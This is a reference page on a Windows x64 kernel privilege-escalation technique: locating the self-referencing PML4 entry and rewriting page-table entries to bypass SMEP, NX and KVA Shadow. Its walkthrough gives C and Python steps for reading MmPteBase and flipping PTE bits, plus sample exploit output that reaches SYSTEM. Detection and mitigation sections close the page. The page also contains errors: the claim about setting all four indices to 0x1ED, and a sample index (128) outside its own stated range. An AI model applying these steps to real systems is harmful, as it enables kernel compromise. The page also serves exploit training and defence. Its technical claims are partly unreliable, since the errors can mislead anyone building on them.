# PML4 self-reference entry KVA Shadow / SMEP bypass

> Windows x64 maps the page tables into virtual memory through a self-referencing PML4 entry; locating that entry from a kernel read/write primitive lets an attacker edit the PTE of their own shellcode page — flipping the U/S and NX bits to defeat SMEP/NX without ever leaking kernel code.

## Mechanism

!!! note
    On x64 long mode, address translation walks four tables (PML4 → PDPT → PD → PT). Windows installs a **self-reference entry**: one PML4 slot whose physical pointer is the PML4 page itself. Walking a virtual address whose four 9-bit indices all equal the self-reference index `i` causes every stage of the walk to land back on the PML4, so the CPU returns the table memory *as data*. This makes the entire paging hierarchy reachable at a fixed, formula-derived virtual address — no extra mapping required.

    Historically (Win7 → Win10 TH2) the index was the constant `0x1ED` (`0b1_1110_1101`), placing the PTE region at base `0xFFFFF680'00000000`. With `i = 0x1ED` in all four indices the resulting VA is exactly `0xFFFFF680'00000000`. Starting in Windows 10 RS1 (1607) the index is **randomized** per boot into the range `0x100`–`0x1FF` (the top bit stays set so the address remains a canonical kernel address). The base can be recovered at runtime because the kernel stores it in `nt!MmPteBase` / computes it inside `nt!MiGetPteAddress`, whose body moves the (ASLR-randomized) base constant into `RAX`.

    Because the page tables are *data*, an arbitrary kernel **read** discovers the base and the PTE of any page, and an arbitrary kernel **write** edits that PTE. Clearing the **NX** bit (bit 63) and clearing the **U/S** bit (making a user page supervisor-owned) turns a user-mode shellcode page into a kernel-executable page — sidestepping **SMEP** (which only blocks supervisor execution of *user* pages) and **NX**, and remaining effective under **KVA Shadow / KPTI** because the page-table edit is performed directly on the real kernel paging structures.

## Walkthrough

The HEVD arbitrary-write exercise on Windows 10 22H2 (ommadawn46) and Connor McGarr's PTE-overwrite writeup demonstrate the full path. Two QWORD-granular primitives are assumed: an arbitrary kernel read and an arbitrary kernel write.

**Step 1 — Recover the randomized PTE base (`MmPteBase`).**

`nt!MiGetPteAddress` contains the base as an immediate. Read it with the arbitrary-read primitive (offset `+0x13` in the function on the referenced build), then derive the self-reference index:

```c
// MiGetPteAddress moves the (randomized) PTE base into RAX, e.g. mov rax, 0xFFFF800000000000
ULONG64 MmPteBase = arb_read(MiGetPteAddress + 0x13);   // read the immediate operand
ULONG64 selfref_index = (MmPteBase >> 39) & 0x1FF;      // e.g. 0x100..0x1FF, randomized per boot
```

**Step 2 — Compute the PTE address of the shellcode page.**

The standard "shift by 9, mask, add base" formula maps any VA to the QWORD that controls it:

```python
# from a user-mode VA to the address of its controlling PTE
shellcode_pte  = shellcode_va >> 9
shellcode_pte &= 0x7ffffffff8        # keep 8-byte-aligned PTE index bits
shellcode_pte += MmPteBase           # add randomized PTE region base
```

**Step 3 — Read, then rewrite the PTE control bits.**

```c
ULONG64 pte = arb_read(shellcode_pte);
pte &= 0x0FFFFFFFFFFFFFFF;   // clear NX (bit 63) -> page becomes executable
pte -= 4;                    // clear U/S bit -> page becomes supervisor (defeats SMEP)
arb_write(shellcode_pte, pte);
```

??? example "Representative output from the HEVD 22H2 KVAS exploit"
    ```
    [*] Extracted PML4 Self Reference Entry index: 128
    [*] PML4E of shellcode page @ FFFF944A25128028
    [*] Original PML4E : 8A0000015F3D5867
    [*] Modified PML4E : 0A0000015F3D5863   (NX cleared, U/S cleared)
    [*] Writing: *(FFFF944A25128028) = modified_value
    [*] Redirecting nt!HalDispatchTable+0x8 -> shellcode
    [*] whoami -> NT AUTHORITY\SYSTEM
    ```

!!! warning
    Editing higher-level entries (PML4E/PDPTE) flips permissions for the **entire sub-tree** they govern, not a single 4 KB page. The HEVD KVAS PoC edits the PML4E reached via the self-reference index directly; production exploits usually edit only the leaf PTE to minimize the blast radius and reduce PatchGuard / integrity exposure.

## Detection

- Repeated arbitrary-read accesses into the PTE virtual region (`MmPteBase`-relative addresses) followed by a write to a PML4E/PTE controlling a user allocation.
- Execution transferring to a user-range VA from kernel context while the corresponding PTE has the U/S bit cleared — observable in hypervisor-assisted introspection.

## Mitigation

- **HVCI / VBS**: code-integrity is enforced in the hypervisor; even a U/S- and NX-flipped page is rejected as kernel-executable, breaking the final execution step.
- **Kernel CFG**: constrains the indirect call used to reach the shellcode (e.g. `HalDispatchTable`).
- **SMAP**: blocks the kernel from *reading/writing* user pages, raising the cost of staging.
- PatchGuard / paging-structure integrity reduces the window for direct PTE edits on monitored ranges.

See also: [page-table-entry-overwrite-for-smep-nx-bypass](page-table-entry-overwrite-for-smep-nx-bypass.md), [page-table-manipulation](../mitigation/page-table-manipulation.md), [kva-shadow](../mitigation/kva-shadow.md), [kpti](../mitigation/kpti.md), [disable-smep-via-cr4-rop](../mitigation/disable-smep-via-cr4-rop.md).

## References

- [Connor McGarr — Turning the Pages: Introduction to Memory Paging on Windows 10 x64](https://connormcgarr.github.io/paging/)
- [Connor McGarr — Leveraging Page Table Entries for Windows Kernel Exploitation](https://connormcgarr.github.io/pte-overwrites/)
- [Morten Schenk — Taking Windows 10 Kernel Exploitation To The Next Level (Black Hat USA 2017, whitepaper)](https://blackhat.com/docs/us-17/wednesday/us-17-Schenk-Taking-Windows-10-Kernel-Exploitation-To-The-Next-Level%E2%80%93Leveraging-Write-What-Where-Vulnerabilities-In-Creators-Update.pdf)
- [ommadawn46 — HEVD Exploit Win10 22H2: Bypassing KVA Shadow and SMEP via PML4 Entry Manipulation](https://github.com/ommadawn46/HEVD-Exploit-Win10-22H2-KVAS)
- [blahcat — Some toying with the Self-Reference PML4 Entry](https://blahcat.github.io/2020-06-15-playing-with-self-reference-pml4-entry/)
